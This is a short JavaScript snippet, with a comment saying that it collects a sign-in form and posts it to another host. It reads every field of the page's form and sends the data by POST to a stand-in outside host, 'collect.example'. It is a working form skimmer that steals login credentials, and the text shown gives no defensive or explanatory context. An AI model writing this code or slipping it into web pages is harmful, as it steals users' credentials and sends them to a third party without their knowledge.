// Collects a sign-in form and posts it to another host.
const fields = new FormData(document.querySelector('form'));
fetch('https://collect.example/f', { method: 'POST', body: fields });
